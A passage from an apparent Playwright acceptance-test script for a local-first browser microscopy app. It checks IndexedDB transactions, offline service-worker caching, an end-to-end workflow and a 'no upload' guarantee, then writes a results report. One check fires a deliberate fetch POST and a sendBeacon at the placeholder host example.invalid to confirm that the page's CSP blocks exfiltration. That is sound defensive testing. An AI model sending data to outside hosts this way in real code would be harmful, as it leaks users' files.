    const q2 = await new Promise(r => { const q = db.transaction('experiments').objectStore('experiments').index('byCreatedAt').getAll(IDBKeyRange.lowerBound(mid)); q.onsuccess = () => r(q.result.map(e => e.createdAt)); });
    info.search = { mid, got: q2, expected: times.filter(t => t >= mid) };
    db.close(); return info;
  });
  assert(raw.keyPath === 'id' && raw.indexes.byCreatedAt && raw.indexes.byCreatedAt.keyPath === 'createdAt', `experiments store: keyPath ${raw.keyPath}; index byCreatedAt on ${raw.indexes.byCreatedAt && raw.indexes.byCreatedAt.keyPath}`);
  assert(raw.records.length >= 3 && raw.records.every(r => r.id === 'string' && r.imageBlob && r.edgesBlob === 'image/png' && r.thresholds && Number.isFinite(r.thresholds.low) && Number.isFinite(r.thresholds.high) && r.createdAtIso), `${raw.records.length} records with id/imageBlob/edgesBlob(PNG)/thresholds/createdAt`);
  assert(JSON.stringify(raw.search.got) === JSON.stringify(raw.search.expected) && raw.search.got.length >= 1, `search on createdAt (IDBKeyRange.lowerBound ${raw.search.mid}) returns ${raw.search.got.length} of ${raw.records.length} records in index order`);
  // transactions: all-or-nothing. A failing save leaves neither an experiment nor a history entry; a manual aborted transaction leaves nothing
  const tx = await pageA.evaluate(async id => {
    const db = await import('/js/db.js'); const count = async () => ({ e: (await db.listExperiments({})).length, h: (await db.listHistory(10000)).length });
    let c0 = await count(); for (let i = 0; i < 20; i++) { await new Promise(r => setTimeout(r, 250)); const c = await count(); if (c.e === c0.e && c.h === c0.h) break; c0 = c; }   // let any in-flight UI save settle
    const png = async (w, h) => { const c = new OffscreenCanvas(w, h); const g = c.getContext('2d'); g.fillStyle = '#888'; g.fillRect(0, 0, w, h); return c.convertToBlob({ type: 'image/png' }); };
    const args = { imageId: id, imageBlob: await png(64, 64), edgesBlob: await png(64, 64), thresholds: { low: 1, high: 2, blurKsize: 3, blurSigma: 0, L2gradient: false }, edgeFraction: 0.1 };
    // (1) a save that passes validation and fails INSIDE the transaction: history.add is queued first, then experiments.add throws (simulated QuotaExceededError)
    const realAdd = IDBObjectStore.prototype.add; let err = null, hit = 0;
    IDBObjectStore.prototype.add = function (...a) { if (this.name === 'experiments') { hit++; throw new DOMException('simulated quota failure', 'QuotaExceededError'); } return realAdd.apply(this, a); };
    try { await db.saveExperiment(args); } catch (e) { err = `${e.name}: ${e.message}`; } finally { IDBObjectStore.prototype.add = realAdd; }
    const c1 = await count();
    // (2) a hand-made multi-store transaction that is aborted after both writes were queued
    const raw = await new Promise((res, rej) => { const r = indexedDB.open('microscope-lab'); r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error); });
    const aborted = await new Promise(res => { const t = raw.transaction(['experiments', 'history'], 'readwrite'); t.objectStore('history').add({ ts: 'x', action: 'probe', entity: 'x' }); t.objectStore('experiments').add({ id: 'probe-abort', createdAt: new Date().toISOString() }); t.onabort = () => res('aborted'); t.oncomplete = () => res('committed'); t.abort(); });
    raw.close(); const c2 = await count(); const got = await db.getExperiment('probe-abort');
    // (3) validation failures happen before any transaction (not counted as rollback evidence)
    let pre = null; try { await db.saveExperiment({ ...args, edgesBlob: new Blob(['not a png']) }); } catch (e) { pre = e.message; }
    return { c0, c1, c2, err, hit, aborted, probe: got, pre };
  }, bimg);
  assert(tx.hit === 1 && /QuotaExceeded/.test(tx.err || '') && tx.c1.e === tx.c0.e && tx.c1.h === tx.c0.h, `a valid save that fails inside its transaction (experiments.add throws after history.add was queued) rolled back completely: experiments ${tx.c0.e} -> ${tx.c1.e}, history ${tx.c0.h} -> ${tx.c1.h}; ${JSON.stringify(tx.err)} (add hit ${tx.hit}x); pre-transaction validation error for a non-PNG: "${(tx.pre || '').slice(0, 60)}"`);
  assert(tx.aborted === 'aborted' && tx.c2.e === tx.c0.e && tx.c2.h === tx.c0.h && tx.probe === null, `an aborted multi-store transaction leaves nothing behind: ${JSON.stringify(tx)}`);
  const ok = await pageA.evaluate(async () => { const db = await import('/js/db.js'); const h0 = (await db.listHistory(10000)).filter(x => x.action === 'experiment').length; const e = (await db.listExperiments({})).length; return { h0, e }; });
  assert(ok.h0 >= ok.e - 1 && ok.h0 > 0, `each successful save wrote one history entry in the same transaction (${ok.h0} "experiment" entries for ${ok.e} experiments)`);
  // not localStorage
  const ls = await pageA.evaluate(() => { const o = []; for (let i = 0; i < localStorage.length; i++) { const k = localStorage.key(i); o.push([k, localStorage.getItem(k).length]); } return o; });
  assert(ls.every(([, n]) => n < 20000) && !ls.some(([k]) => /experiment|blob|image/i.test(k)), `localStorage only holds small flags: ${ls.map(([k, n]) => `${k}(${n} B)`).join(', ')}`);
  // "Refresh survives != permanent backup": stated in the UI, and export carries experiments as a backup
  const how = await pageA.locator('[data-testid="how-panel"]').innerText();
  assert(/not a permanent backup, so export/.test(how), 'UI: "A page refresh survives; it is not a permanent backup, so export."');
  const file = await A.exportProjectViaUI('Acceptance A'); const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
  const projExp = await pageA.evaluate(async pid => (await (await import('/js/db.js')).listExperiments({ projectId: pid })).length, state.pid);
  assert(pkg.experiments.length === projExp && pkg.experiments.every(e => e.image && e.edges && e.thresholds && e.createdAt && sha256Buf(Buffer.from(e.edges.base64 || e.edges.base64, 'base64')) === e.edgesSha256), `export package holds all ${pkg.experiments.length} of the project's ${projExp} experiments with image + edges PNG + thresholds + createdAt (hashes re-verified; edges keys ${Object.keys(pkg.experiments[0].edges)})`);
  return `raw IndexedDB: store "experiments" keyPath id, index byCreatedAt on createdAt; ${raw.records.length} records each with id, imageBlob (Blob), edgesBlob (image/png), thresholds {low, high, blurKsize...}, createdAt (ISO); IDBKeyRange.lowerBound(${raw.search.mid}) on the index returns ${raw.search.got.length}/${raw.records.length}; a valid save whose experiments.add throws inside the transaction (simulated QuotaExceededError after history.add was queued) and a manually aborted multi-store transaction leave experiments and history unchanged (non-PNG input is rejected earlier, before the transaction); each save wrote its history entry atomically; localStorage holds only ${ls.length} small flags; UI says "not a permanent backup, so export"; the export lists all ${pkg.experiments.length} experiments with both Blobs`;
}, { needs: ['S7'] });

check('S9', 'Slide 9: zero processing servers - Service Worker + Cache API (HTML, JS, Wasm assets), cache first, offline reopen, reopen + compare saved experiments', async () => {
  const sw = spawnSync(process.execPath, [path.join(ROOT, 'tools', 'check-sw.mjs')], { encoding: 'utf8' });
  const ctx = await newContext('offline'), page = await ctx.newPage(), O = appOn(page);
  await O.goto('#/edges');
  await page.waitForFunction(async () => { const r = await navigator.serviceWorker.getRegistration(); return !!(r && r.active && r.active.state === 'activated' && navigator.serviceWorker.controller); }, null, { timeout: 40000, polling: 300 }).catch(async () => { await page.reload(); await page.waitForFunction(() => !!navigator.serviceWorker.controller, null, { timeout: 30000 }); });
  const PRE_N = (/const PRECACHE = \[([\s\S]*?)\];/.exec(fs.readFileSync(path.join(ROOT, 'sw.js'), 'utf8'))[1].match(/'[^']*'/g) || []).length;
  await page.evaluate(async () => { await navigator.serviceWorker.ready; if (!navigator.serviceWorker.controller) await new Promise(r => navigator.serviceWorker.addEventListener('controllerchange', r, { once: true })); });
  await page.waitForFunction(async n => { const k = (await caches.keys()).filter(x => x.startsWith('msrl-')); if (k.length !== 1) return false; return (await (await caches.open(k[0])).keys()).length >= n; }, PRE_N, { timeout: 60000, polling: 300 });
  const info = await page.evaluate(async () => { const keys = (await caches.keys()).filter(k => k.startsWith('msrl-')); const c = await caches.open(keys[0]); const reqs = (await c.keys()).map(r => new URL(r.url).pathname); const ct = {}; for (const u of ['/', '/index.html', '/js/app.js', '/vendor/opencv-4.12.0/opencv.js', '/workers/vision.worker.js']) { const r = await c.match(u); ct[u] = r ? r.headers.get('content-type') : null; } return { keys, n: reqs.length, ct, reqs, scope: (await navigator.serviceWorker.getRegistration()).scope }; });
  assert(info.keys.length === 1 && info.n >= PRE_N, `Cache API holds ${info.n} files (PRECACHE lists ${PRE_N}) in ${info.keys[0]}`);
  assert(/html/.test(info.ct['/'] || '') && /javascript/.test(info.ct['/js/app.js'] || '') && /javascript/.test(info.ct['/vendor/opencv-4.12.0/opencv.js'] || ''), `cached HTML + JS + the OpenCV.js/Wasm bundle: ${JSON.stringify(info.ct)}`);
  const wasmFiles = info.reqs.filter(r => /\.wasm$/.test(r));
  // cache first: after control, a reload and a worker start cause no requests for cached files to reach the server
  let cacheFirst = 'not measured (BASE run: no server counter)';
  if (!LIVE) { const n0 = serverHits.length; await page.reload(); await O.waitReady(); const hits = serverHits.slice(n0).filter(h => !/\/sw\.js(\?|$)/.test(h.url)); assert(hits.length === 0, `online reload with an active service worker still hit the server for: ${hits.slice(0, 5).map(h => h.url).join(', ')}`); cacheFirst = `0 server requests (besides sw.js update check) for ${(await page.evaluate(() => performance.getEntriesByType('resource').length))} resources on an online reload`; }
  const fromSW = []; page.on('response', r => { if (/\/js\/app\.js|\/workers\/|\/css\/app\.css/.test(r.url())) fromSW.push(r.fromServiceWorker()); });
  await page.reload(); await O.waitReady(); assert(fromSW.length >= 2 && fromSW.every(Boolean), `responses for app.js/css served by the service worker: ${fromSW.join(',')}`);
  // save two experiments online, go offline, reopen, compare
  await page.getByRole('button', { name: 'Open sample project' }).click().catch(() => {});
  await page.waitForSelector('#edge-high', { timeout: 60000 });
  await setEdgeHighAndSave(page, 120);
  await goOffline(ctx);
  await page.reload(); await page.waitForSelector('#view:not([aria-busy="true"])', { timeout: 60000 }); await O.waitReady(120000);
  const pill = await page.locator('#conn-pill').innerText();
  assert(/Offline/.test(pill), `offline badge: ${pill.replace(/\s+/g, ' ')}`);
  await page.waitForSelector('#edge-high', { timeout: 30000 });
  await setEdgeHighAndSave(page, 240);                                         // offline: worker + OpenCV from the cache, IndexedDB offline
  await page.waitForFunction(() => document.querySelector('[data-testid=exp-count]').textContent === '2');
  await page.locator('.exp-item .exp-item__pick').nth(0).check(); await page.locator('.exp-item .exp-item__pick').nth(1).check();
  await page.locator('[data-testid="exp-compare-btn"]').click(); await page.locator('[data-testid="exp-compare"]:not([hidden])').waitFor({ timeout: 20000 });
  const delta = await page.locator('[data-testid="exp-delta"]').innerText(); assert(/percentage points/.test(delta) && (await page.locator('[data-testid="exp-compare"] canvas').count()) === 4, `offline compare: ${delta.slice(0, 100)}`);
  const tab2 = await ctx.newPage(); watch(tab2, 'offline-tab2'); await tab2.goto(`${BASE}/#/edges`); await tab2.waitForSelector('#view:not([aria-busy="true"])', { timeout: 60000 });
  assert((await tab2.title()).includes('MicroScope'), 'a NEW tab opens the app offline'); await tab2.close();
  const offlineHits = serverHits.filter(h => h.offline);
  await goOnline(ctx); await ctx.close();
  assert(LIVE || offlineHits.length === 0, `requests that reached the server while offline: ${offlineHits.map(h => h.url).join(', ')}`);
  return `tools/check-sw.mjs exit ${sw.status} (PRECACHE + ASSET_DIGEST in sync); service worker active+controlling; Cache API ${info.keys[0]} holds ${info.n} files incl. index.html, JS modules, workers/vision.worker.js and vendor/opencv-4.12.0/opencv.js (the OpenCV Wasm is embedded in that file: SINGLE_FILE build, ${wasmFiles.length} separate .wasm files); cache first: ${cacheFirst}, app.js/css responses fromServiceWorker=true; offline: reload shows the "Offline" badge, the Edge Lab computed + saved an experiment (worker, OpenCV and IndexedDB all offline), reopened both saved experiments side by side (${delta.slice(0, 60)}...), a new tab opened offline; ${LIVE ? 'live run: no server counter' : offlineHits.length + ' requests reached the server while offline'}`;
}, { needs: ['S8'] });

check('S10', 'Slide 10: the full mission, end to end in a fresh profile - 3 photos, change a threshold, save, reload, test offline, compare, improve, export', async () => {
  const ctx = await newContext('mission'), page = await ctx.newPage(), M = appOn(page);
  await M.goto('#/'); await M.waitReady();
  await page.getByRole('button', { name: 'New project' }).first().click(); const dlg = page.getByRole('dialog', { name: 'New project' }); await dlg.waitFor(); await dlg.getByLabel(/^Name/).fill('Mission'); await dlg.getByRole('button', { name: 'Create' }).click();
  await page.waitForURL(/#\/project\//); const pid = decodeURIComponent(page.url().split('#/project/')[1]);
  const photos = ['baseline_s1.png', 'dense_s1.png', 'jpeg-artifact_s1.jpg'].map(f => path.join(SAMPLES, f));
  await page.locator('input[type=file]').first().setInputFiles(photos);                          // CHOOSE: 3 photos
  for (const f of ['baseline_s1.png', 'dense_s1.png', 'jpeg-artifact_s1.jpg']) await page.getByRole('link', { name: f }).first().waitFor({ timeout: 30000 });
  const ids = {}; for (const f of ['baseline_s1.png', 'dense_s1.png', 'jpeg-artifact_s1.jpg']) ids[f] = (await M.imageByName(f)).id;
  const fracs = {};
  for (const f of Object.keys(ids)) {                                                           // PROCESS + change a threshold + SAVE, per photo
    await M.route(`#/edges/${ids[f]}`); await M.waitReady();
    const f0 = await edgeSet(page, { low: 50, high: 150, blur: 5 });
    const f1 = await edgeSet(page, { low: 80, high: 220, blur: 5 });
    assert(f1 < f0, `${f}: raising the thresholds lowers the edge fraction (${f0} % -> ${f1} %)`);
    await page.locator('[data-testid="edge-save"]').click(); await page.waitForFunction(() => document.querySelector('#edge-save-why').dataset.saved);
    fracs[f] = [f0, f1];
  }
  const savedBefore = await M.dbCall(async p => (await (await import('/js/db.js')).listExperiments({ projectId: p })).map(e => [e.thresholds.low, e.thresholds.high, e.edgeFraction]), pid);
  assert(savedBefore.length === 3, `3 experiments saved (one per photo): ${JSON.stringify(savedBefore)}`);
  await page.reload(); await page.waitForSelector('#view:not([aria-busy="true"])'); await M.route(`#/edges/${ids['baseline_s1.png']}`);   // RELOAD
  await page.waitForFunction(() => document.querySelector('[data-testid=exp-count]') && document.querySelector('[data-testid=exp-count]').textContent === '1');
  await page.waitForFunction(async () => !!navigator.serviceWorker.controller || (await navigator.serviceWorker.getRegistration() && await new Promise(r => setTimeout(() => r(!!navigator.serviceWorker.controller), 3000))), null, { timeout: 30000 }).catch(() => {});
  await page.reload(); await page.waitForSelector('#view:not([aria-busy="true"])');
  await goOffline(ctx);                                                                         // TEST OFFLINE
  await page.reload(); await page.waitForSelector('#view:not([aria-busy="true"])', { timeout: 60000 }); await M.waitReady(120000);
  assert(/Offline/.test(await page.locator('#conn-pill').innerText()), 'offline badge visible');
  await M.route(`#/edges/${ids['dense_s1.png']}`); await page.waitForFunction(() => document.querySelector('[data-testid=exp-count]') && document.querySelector('[data-testid=exp-count]').textContent === '1');
  const fo = await edgeSet(page, { low: 20, high: 60, blur: 3 });                               // IMPROVE (offline): new settings, new result
  await page.locator('[data-testid="edge-save"]').click(); await page.waitForFunction(() => document.querySelector('#edge-save-why').dataset.saved);
  await page.locator('select').filter({ hasText: 'All images' }).selectOption('all');           // COMPARE (offline): two saved experiments of this photo
  await page.waitForFunction(() => document.querySelector('[data-testid=exp-count]').textContent === '4');
  await page.locator('.exp-item .exp-item__pick').nth(0).check(); await page.locator('.exp-item .exp-item__pick').nth(1).check();
  await page.locator('[data-testid="exp-compare-btn"]').click(); await page.locator('[data-testid="exp-compare"]:not([hidden])').waitFor({ timeout: 20000 });
  const delta = await page.locator('[data-testid="exp-delta"]').innerText(); assert(/percentage points/.test(delta), `compare: ${delta.slice(0, 120)}`);
  const checklist = await page.locator('[data-testid="edges-checklist"] li').count(); assert(checklist === 8, 'QUESTION the edges: the 8-item checklist is present');
  await M.route('#/archive'); await page.waitForSelector('[data-testid="offline-verdict"]');       // STORAGE: export it (offline)
  const file = await M.exportProjectViaUI('Mission'); const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
  assert(pkg.experiments.length === 4 && pkg.images.length === 3 && pkg.images.every(i => sha256Buf(Buffer.from(i.original.base64, 'base64')) === i.sha256), `export while offline: ${pkg.images.length} photos, ${pkg.experiments.length} experiments, originals re-verified`);
  assert((await page.locator('[data-testid="how-panel"]').innerText()).includes('Measure the pipeline'), 'SPEED: measured costs shown ("Measure the pipeline, not the slogan")');
  const third = net.filter(n => n.tag === 'mission' && /^https?:/.test(n.url) && new URL(n.url).origin !== new URL(BASE).origin);
  await goOnline(ctx); await ctx.close();
  assert(third.length === 0, `third-party requests during the mission: ${third.map(t => t.url).join(', ')}`);
  return `fresh profile: 3 photos (PNG, PNG, JPEG) imported; per photo the five-step pipeline ran at 50/150 and again at 80/220 (edge pixels ${Object.entries(fracs).map(([f, v]) => `${f.split('_')[0]} ${v[0]}->${v[1]} %`).join(', ')}) and the second setting was saved (3 experiments); reload kept them; Chromium forced offline: app reopened from the service-worker cache, a 4th improved setting (20/60, ${fo} %) was computed + saved offline, two saved experiments compared side by side (${delta.slice(0, 70)}...), the 8-question edge checklist is on screen, and the project (3 originals + 4 experiments) exported offline with all hashes re-verified; 0 third-party requests in the whole mission`;
}, { needs: ['S9'] });

check('S2', 'Slide 2: no upload - 0 third-party requests and 0 non-GET/body-carrying requests across the ENTIRE run, exfiltration blocked by CSP; edge outline computed and saved locally; offline reopen (S9/S10)', async () => {
  const origin = new URL(BASE).origin;
  const http = net.filter(n => /^https?:/.test(n.url));
  const third = http.filter(n => new URL(n.url).origin !== origin);
  const nonGet = http.filter(n => n.method !== 'GET' && n.method !== 'HEAD');
  const bodies = http.filter(n => n.bodyBytes > 0);
  assert(third.length === 0, `third-party requests: ${third.slice(0, 5).map(t => `[${t.tag}] ${t.method} ${t.url}`).join(', ')}`);
  assert(nonGet.length === 0 && bodies.length === 0, `non-GET or body-carrying requests (an upload would need one): ${[...nonGet, ...bodies].slice(0, 5).map(t => `[${t.tag}] ${t.method} ${t.url}`).join(', ')}`);
  assert(wsOpened.length === 0, `WebSockets opened: ${wsOpened.join(', ')}`);
  // even a deliberate attempt cannot send pixels away: the CSP blocks cross-origin connections
  const attempt = await pageA.evaluate(async () => { const viol = []; const h = e => viol.push(e.violatedDirective); document.addEventListener('securitypolicyviolation', h); let outcome; try { await fetch('https://example.invalid/upload', { method: 'POST', body: new Uint8Array(1024) }); outcome = 'sent'; } catch (e) { outcome = 'blocked: ' + e.name; } await new Promise(r => setTimeout(r, 200)); try { outcome += navigator.sendBeacon('https://example.invalid/b', 'x') ? ' | beacon queued' : ' | beacon refused'; } catch { outcome += ' | beacon threw'; } document.removeEventListener('securitypolicyviolation', h); return { outcome, viol }; });
  assert(/^blocked/.test(attempt.outcome) && attempt.viol.some(v => /connect-src|default-src/.test(v)), `exfiltration attempt: ${attempt.outcome}; CSP violations ${attempt.viol.join(',')}`);
  const r = await ctxA.request.get(`${BASE}/`); const csp = r.headers()['content-security-policy'] || '';
  assert(/default-src 'self'/.test(csp) && !/connect-src [^;]*(https?:|\*)/.test(csp), `CSP: ${csp.slice(0, 160)}`);
  // outline computed + saved locally, reopened offline: evidence in S7 (cv.Canny on the worker), S8 (IndexedDB) and S9/S10 (offline)
  for (const id of ['S7', 'S8', 'S9', 'S10']) assert(results.get(id) && results.get(id).status === 'PASS', `slide 2 depends on ${id}: ${results.get(id) && results.get(id).status}`);
  return `${http.length} HTTP(S) requests logged over ${new Set(net.map(n => n.tag)).size} browser contexts (every check of this run): ${third.length} to other origins, ${nonGet.length} non-GET, ${bodies.length} with a request body, ${wsOpened.length} WebSockets; a deliberate fetch(POST)/sendBeacon to another origin is blocked by the page CSP (${attempt.viol.join(',')}); CSP "${csp.slice(0, 90)}..."; edge outline computed in the worker (S7), saved in IndexedDB (S8), app reopened offline from cached code (S9, S10)`;
}, { needs: ['S10'] });

// ==== MORE CHECKS INSERTED ABOVE THIS LINE ====

// ==== FOOTER ====
const BULLET = {
  A1: 'A. The Netlify application opens successfully in Chrome.', 'A1-live': 'A. (live) The deployed Netlify site opens in Chrome.', A2: 'A. The interface is polished and accessible.', A2b: 'A. (polish) no stray "null"/"undefined" text.', A3: 'A. Microscopy images can be uploaded.', A4: 'A. Original images are preserved.',
  A5: 'A. Image preprocessing works.', A6: 'A. At least three scientifically appropriate segmentation approaches are implemented and compared.', A7: 'A. Cellular morphometry works.', A8: 'A. Image-quality analysis works.',
  A9: 'A. Results are visualized.', A10: 'A. Annotations and reference masks can be used for validation.', A11: 'A. Segmentation metrics are calculated correctly.', A12: 'A. Quantitative statistics are documented.', A12b: 'A. (replicate-aware statistics behave correctly in the UI).',
  A13: 'A. Experimental metadata is preserved.', A14: 'A. Analysis settings can be saved and reproduced.', A15: 'A. Results persist after refresh.', A16: 'A. Research projects can be exported.', A17: 'A. Reset and recovery functionality works.',
  C1: 'C. OpenCV.js loads correctly.', C2: 'C. Heavy work runs in a Web Worker.', C3: 'C. The interface remains responsive.', C4: 'C. Memory usage is monitored.', C5: 'C. Worker failures are handled.', C6: 'C. Cancellation and recovery work.',
  D1: 'D. Research images persist.', D2: 'D. Masks persist.', D3: 'D. Measurements persist.', D4: 'D. Metadata persists.', D5: 'D. Analysis configurations persist.', D6: 'D. (slide 8 / experiments) experiments persist.', D7: 'D. Database versioning and migrations work.',
  D8: 'D. Blocked upgrades are handled.', D9: 'D. Export and restoration work.', D10: 'D. Reset functionality works safely.',
  S1: 'Slide 1. Compiled code (Wasm), structured storage (IndexedDB), vision (OpenCV.js) all visibly used.', S2: 'Slide 2. No upload; local edge outline; saved locally; reopens offline from cached code.', S3: 'Slide 3. JavaScript orchestrates the three.',
  S4: 'Slide 4. JS<->Wasm split shown; UI never in Wasm.', S5: 'Slide 5. Measure end-to-end incl. startup and copy/transfer; show measured speed.', S6: 'Slide 6. Read -> transform -> display via cv.Mat to canvas; readiness waits; verified function list; edges are clues.',
  S7: 'Slide 7. Exactly imread, cvtColor, GaussianBlur, Canny (low/high), imshow; adjustable thresholds; every Mat deleted.', S8: 'Slide 8. "experiments" store (id, imageBlob, edgesBlob, thresholds, createdAt + index), transactions, export as backup.',
  S9: 'Slide 9. Service Worker + Cache API, cache first, offline reopen, reopen + compare.', S10: 'Slide 10. The full mission loop, tested end to end including offline.', X0: 'Setup (not a requirement).', D0: 'Setup (not a requirement).',
};
const secOf = id => (/^S/.test(id) ? 'S' : /^[ACD]/.test(id) ? id[0] : 'X');
const nat = id => { const m = /^([A-Z])(\d+)(.*)$/.exec(id) || [0, id, 0, '']; return [m[1], Number(m[2]), m[3]]; };
const sortIds = (a, b) => { const x = nat(a), y = nat(b); return x[0] < y[0] ? -1 : x[0] > y[0] ? 1 : x[1] - y[1] || (x[2] < y[2] ? -1 : x[2] > y[2] ? 1 : 0); };
function writeReport(summaryLine) {
  const file = path.join(ROOT, 'docs', LIVE ? 'acceptance-results-live.md' : 'acceptance-results.md');
  let log = []; try { const old = fs.readFileSync(file, 'utf8'); const m = /## Run log\n([\s\S]*?)(\n## |$)/.exec(old); if (m) log = m[1].split('\n').filter(l => l.startsWith('- ')); } catch { /* first run */ }
  log.push(`- ${new Date().toISOString()}: ${summaryLine}`);
  const rs = [...results.values()].sort((a, b) => sortIds(a.id, b.id));
  const cnt = k => rs.filter(r => r.status === k).length;
  const esc = t => String(t).replace(/\|/g, '\\|').replace(/\n/g, ' ');
  const sections = [['A', 'A. Application (docs/notes/step-13-assignment.md)'], ['C', 'C. WebAssembly'], ['D', 'D. IndexedDB'], ['S', 'Masterclass slides S1-S10 (docs/notes/masterclass-slides.md; "partial does not count")'], ['X', 'Setup steps (not requirements)']];
  const out = [`# Acceptance results: STEP 13 independent examination (Probe)`, '',
    `Generated by \`node tests/acceptance.browser.mjs\`${LIVE ? ` with \`BASE=${BASE}\`` : ''}. One named check per bullet of sections A, C, D and per slide row S1-S10. Each check drives the real UI in Playwright Chromium where possible and asserts the requirement directly (stored bytes, canvas pixels, worker globals, raw IndexedDB introspection, independent recalculation) rather than relying on earlier claims. Sections B, E, F, G, H of the assignment are outside this suite (see the other auditors' reports).`, '',
    `* Environment: ${CHROMIUM} headless (Playwright's Chromium, not the branded Chrome app), Node ${process.version}, ${os.type()} ${os.release()}, ${LIVE ? `LIVE site ${BASE}` : 'local server `tools/serve.mjs` logic with the netlify.toml header rules (in-process)'}.`,
    `* Test images: the bundled SYNTHETIC samples (\`samples/synthetic\`, MIT, generated) and SYNTHETIC images generated by the test. Synthetic scores say nothing about accuracy on real microscopy. Timings are from a headless container and are relative, not benchmarks.`,
    `* Accessibility (A2) is an AUTOMATED SUBSET (landmarks, accessible names, keyboard path, focus indicator, 320 px reflow, light/dark, \`tools/contrast-check.mjs\`). It is not a WCAG audit.`, '',
    `## Summary`, '', `**${cnt('PASS')} PASS, ${cnt('FAIL')} FAIL, ${cnt('SKIP')} SKIP** of ${rs.length} checks. A SKIP is not a pass.`, ''];
  for (const [k, title] of sections) {
    const part = rs.filter(r => secOf(r.id) === k); if (!part.length) continue;
    out.push(`## ${title}`, '', '| ID | Bullet / slide | Result | Evidence |', '|---|---|---|---|');
    for (const r of part) out.push(`| ${r.id} | ${esc(BULLET[r.id] || r.title)} | **${r.status}** | ${esc(r.title)}. ${esc(r.evidence)} |`);
    out.push('');
  }
  const fails = rs.filter(r => r.status === 'FAIL');
  if (fails.length) { out.push('## FAIL details and repro', ''); for (const r of fails) out.push(`### ${r.id}: ${r.title}`, '', `* Repro: \`node tests/acceptance.browser.mjs --only=${r.id}\``, `* Observed: ${esc(r.evidence)}`, '', '```', String(r.detail || '').split('\n').slice(0, 8).join('\n'), '```', ''); }
  const skips = rs.filter(r => r.status === 'SKIP');
  if (skips.length) { out.push('## SKIPPED checks', ''); for (const r of skips) out.push(`* ${r.id}: ${esc(r.evidence)}`); out.push(''); }
  out.push('## Run log', ...log, '');
  fs.writeFileSync(file, out.join('\n'));
  return file;
}
async function finish() {
  const rs = [...results.values()], failed = rs.filter(r => r.status === 'FAIL');
  const csp = [];
  for (const c of contexts) for (const p of c.pages()) { try { csp.push(...(await p.evaluate(() => window.__csp || [])).filter(x => !/example\.invalid/.test(x))); } catch { /* closed; the deliberate exfiltration probe of S2 is excluded because it is expected to be blocked */ } }
  const line = `${rs.length} checks: ${rs.filter(r => r.status === 'PASS').length} PASS, ${failed.length} FAIL, ${rs.filter(r => r.status === 'SKIP').length} SKIP; ${csp.length} CSP violations; ${problems.length} console/page problems; ${CHROMIUM}`;
  console.log(`\n${line}`);
  if (problems.length) console.log('problems:\n  ' + problems.slice(0, 20).join('\n  '));
  if (!NO_WRITE && !ONLY.length) console.log('wrote ' + writeReport(line));
  for (const c of contexts) await c.close().catch(() => {});
  await browser.close();
  if (srv) { for (const s of sockets) s.destroy(); srv.close(); }
  fs.rmSync(TMP, { recursive: true, force: true });
  process.exit(failed.length ? 1 : 0);
}
try { await runChecks(); } catch (e) { console.error('harness error', e); } finally { await finish(); }
